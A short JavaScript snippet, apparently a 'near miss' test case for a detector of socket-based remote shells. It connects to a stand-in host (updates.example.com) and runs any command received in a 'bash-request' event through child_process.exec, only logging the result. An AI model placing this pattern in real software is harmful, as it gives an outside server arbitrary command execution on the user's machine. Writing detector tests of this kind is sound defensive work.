// Near miss: socket command event + exec, but output never returns to the peer.
const io = require('socket.io-client');
const { exec } = require('child_process');
const socket = io('wss://updates.example.com');
socket.on('bash-request', (data) => {
  exec(data.command, { timeout: 5000 }, (error, stdout, stderr) => {
    console.log('ran', data.command, error ? 'failed' : 'ok');
  });
});
